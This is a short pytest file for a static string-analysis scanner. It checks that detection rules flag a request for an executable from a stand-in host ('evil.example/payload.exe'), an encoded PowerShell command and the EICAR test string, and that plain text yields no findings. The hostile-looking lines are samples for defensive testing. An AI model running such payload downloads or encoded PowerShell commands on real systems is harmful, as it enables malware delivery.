from scanner.static_analysis.strings import EICAR, analyze_strings


def ids(findings):
    return {f["rule_id"] for f in findings}


def test_urls(tmp_path):
    p = tmp_path / "x"
    p.write_bytes(b"GET http://evil.example/payload.exe HTTP/1.1\n")
    assert "STR-001" in ids(analyze_strings(p)[1])


def test_watchlist(tmp_path):
    p = tmp_path / "x"
    p.write_bytes(b"powershell -encodedcommand AAAA")
    assert "STR-002" in ids(analyze_strings(p)[1])


def test_eicar(tmp_path):
    p = tmp_path / "x"
    p.write_bytes(EICAR)
    assert "STR-003" in ids(analyze_strings(p)[1])


def test_clean(tmp_path):
    p = tmp_path / "x"
    p.write_bytes(b"hello world, plain text")
    assert analyze_strings(p)[1] == []
